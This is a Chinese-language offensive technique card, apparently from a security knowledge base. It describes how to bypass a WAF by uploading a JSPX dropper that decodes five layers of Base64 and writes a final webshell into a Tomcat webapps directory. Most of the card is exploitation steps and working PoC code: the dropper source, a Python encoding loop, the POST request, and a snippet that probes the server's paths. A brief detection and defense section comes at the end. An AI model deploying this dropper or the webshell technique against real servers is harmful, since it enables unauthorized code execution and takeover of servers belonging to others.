---
id: web-generic-file-upload-jsp-base64-multilayer-dropper-write-shell
title: 多层 Base64 请求编码 + 解码型 JSPX dropper 绕过 WAF 写最终 WebShell：上传只含 Base64 解码/FileWriter 的脚本，运行时落盘并定位 Tomcat webroot
type: scenario
domain: web
path: web/generic/file-upload
technique: jsp-base64-multilayer-dropper-webshell-write
aliases:
- 五层 base64 绕过 waf
- base64 编码写 shell
- JSP dropper 写马
- 上传解码器 JSP
- Tomcat getRealPath 定位
- user.dir tomcat bin
tags:
- web
- file-upload
- jsp
- jspx
- base64
- waf-bypass
- webshell
- tomcat
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V824
  verified_at: '2026-11-15T17:42:48+08:00'
  notes: 已对照原文与16图核对：原文 dropper 为五层 base64.decode + FileWriter 写 D:/tomcat8/webapps/declare/static/upload/test.jsp，卡片 PoC 五层解码与路径一致；img12 user.dir=D:\tomcat8\bin、img13 getRealPath=D:\tomcat8\webapps\declare\test.jsp；img14 POST x=(大体积 base64) 响应「写入成功」，卡片步骤 4 与 10666 字节请求体一致；img15 whoami 回显 win08-130\administrator（原文称 System，卡片未写死权限，处理正确）。两层被拦、五层放行的 fuzz 结论按原文。affected_versions 未设正确（原文无组件版本）。dedup：与 classloader 内嵌 Base64 dropper 卡（静态文件免杀、载荷内嵌）与 encrypted-webshell 卡（加密马）检测点/载荷传输方式不同，append 成立。未实际复现。
---

## 一句话结论

当 WAF 同时拦截上传文件里的 JSP 危险标记和请求体里的明文 WebShell 时，先上传一个只包含 `Base64.Decoder` 解码与 `FileWriter` 写文件、没有任何 `Runtime/exec/<%` 特征的 JSPX "dropper"，再向它 POST 多层 Base64 编码的最终 WebShell：WAF 在上传内容与请求体两处都只看到无害代码/密文，dropper 在服务端解码多层 Base64 并把明文写到 `application.getRealPath()` 定位到的 webapps 绝对路径，最终得到一个可正常执行的 WebShell（原文在 Windows Server 2008 R2 + Tomcat 8 上 getshell）。

## 原理

- **上传内容检测绕过**：dropper 源码只使用 `java.util.Base64`、`java.io.File/FileWriter` 与 `request.getParameter`，不含 `Runtime`、`exec`、`ProcessBuilder`、`<%` 等特征（连 scriptlet 都是用自定义命名空间前缀写的，见关联卡），WAF 对上传文件的内容检测无从命中。
- **请求体检测绕过**：最终 WebShell 的明文不随请求发送，而是先做多层 Base64；原文实测两层 Base64 仍被深信服 WAF 检测，fuzz 到五层后放行——每一层解码后仍是 Base64 文本，WAF 的递归解码深度/特征匹配有上限，看到的是高熵字符串，不含 `<%@`、`Runtime` 等标记。
- **服务端解码落盘**：dropper 里 `base64.decode(...)` 连续调用五次，把 `request.getParameter("x")` 还原成明文，再用 `FileWriter` 写入固定绝对路径。最终文件是普通 JSP，不依赖任何动态执行函数，运行环境与容器行为一致。
- **Tomcat 绝对路径定位**：Tomcat 的进程工作目录是 `tomcat/bin`（不是 webapps），相对路径写入会落到 bin；用 `System.getProperty("user.dir")` 确认 CWD，用 `application.getRealPath("test.jsp")` 取得 Web 应用在 `webapps` 下的真实目录（原文 `D:\tomcat8\webapps\declare\test.jsp`），推出上传目录的绝对路径，避免写错位置。
- **为什么成立**：WAF 检查的是"传输/存储形态"，攻击载荷的真实语义只在服务端解码后出现；再配合上传目录可访问、可执行 JSP，形成完整 getshell 链。

## 触发条件

- 已取得一个可执行 JSP/JSPX 的上传点（扩展名绕过 + 内容绕过后能落地脚本，原文同时用了尾斜杠与自定义命名空间）。
- WAF 对上传文件内容与请求体做基于明文特征/有限层解码的检测，且不阻断大体积 Base64 请求。
- 能够通过回显或带外确认 dropper 的运行结果与目标绝对路径（`user.dir`、`getRealPath`）。
- Web 应用目录可写、上传目录可 Web 访问并由容器解析 JSP。

## 利用步骤

1. 先上传只做 Base64 解码与写文件的 JSPX dropper（原文写到 `D:/tomcat8/webapps/declare/static/upload/test.jsp`），内容用自定义命名空间 `<hi:scriptlet>` 包裹，避免 `<%`/`<jsp:` 标记。
2. 访问 dropper 验证执行（如 `out.println("ok")` 或写入测试文件）。
3. 在 dropper 内先用 `System.getProperty("user.dir")` 与 `application.getRealPath("test.jsp")` 打印 CWD 与 webroot，确定最终 shell 的绝对路径。
4. 本地把最终 WebShell 明文做五层 Base64，作为参数 `x` POST 给 dropper（原文请求体 10666 字节，响应 `写入成功`）。
5. 访问写出的最终 shell（如 `.../static/upload/test.jsp`），执行 `whoami` 等命令验证权限。

## PoC

```xml
<hi xmlns:hi="http://java.sun.com/JSP/Page">
    <hi:directive.page import="java.util.Base64,java.io.*"/>
    <hi:scriptlet>
        File file = new File("D:/tomcat8/webapps/declare/static/upload/test.jsp");
        FileWriter fileOut = new FileWriter(file);
        Base64.Decoder base64 = Base64.getDecoder();
        byte[] str = base64.decode(base64.decode(base64.decode(base64.decode(base64.decode(
                request.getParameter("x").getBytes("utf-8"))))));
        fileOut.write(new String(str, "utf-8"));
        out.println("写入成功");
        fileOut.close();
    </hi:scriptlet>
</hi>
```

```text
# 生成五层 Base64 参数（shell.jsp 为最终 WebShell 明文）
#   import base64
#   d = open('shell.jsp','rb').read()
#   for _ in range(5):
#       d = base64.b64encode(d)
#   print(d.decode())

# 发送到已上传的 dropper 地址
POST /declare/static/upload/<dropper>.jspx
Content-Type: application/x-www-form-urlencoded

x=<五层 Base64 字符串>
```

```text
# 路径探测片段（放在 dropper 中先执行）
String path1 = System.getProperty("user.dir");          // D:\tomcat8\bin
String path2 = application.getRealPath("test.jsp");     // D:\tomcat8\webapps\declare\test.jsp
out.println(path1 + " | " + path2);
```

## 变体与关联

- 自定义命名空间前缀绕过 JSP 标记检测见 [[web-generic-file-upload-jspx-custom-namespace-prefix-scriptlet-waf-bypass]]；尾斜杠绕过扩展名见 [[web-generic-file-upload-filename-trailing-slash-waf-extension-bypass]]。
- 用 AES/RSA/异或等强加密替代多层 Base64、或直接上传加密马，见 [[web-generic-file-upload-encrypted-webshell-av-bypass]]；Base64 data URI 生成 JSP 后缀的另一种入口见 [[web-generic-file-upload-base64-data-uri-extension-jsp]]。
- JSP 文件级多编码（BOM/pageEncoding）绕过检测的思路见 [[web-generic-file-upload-jsp-multi-encoding-pageencoding-waf-bypass]]；本卡是"请求参数多编码 + dropper 落盘"。
- 编码层数不是固定值：原文两层仍被拦、五层通过，实际按目标 WAF 的解码深度 fuzz。

## 检测与防御

- 检测：上传文件中出现 `Base64.getDecoder()`/`FileWriter` + 向 webapps 绝对路径写文件的组合；请求中出现大体积高熵 Base64 参数；短时间内上传文件后又出现 JSP 文件写出/访问；`post` 参数解码后出现 `<%`/`Runtime` 等标记（WAF 应做递归解码而非单层）。
- 防御：上传白名单 + 内容真实类型检测，上传目录禁止脚本执行（容器层面）且不与 Web 根混放；WAF 对 Base64 做多层解码/熵检测并限制嵌套编码；监控 webapps 目录文件创建与 JSP 文件完整性；以最小权限运行容器，避免 shell 拿到 SYSTEM/管理员权限。
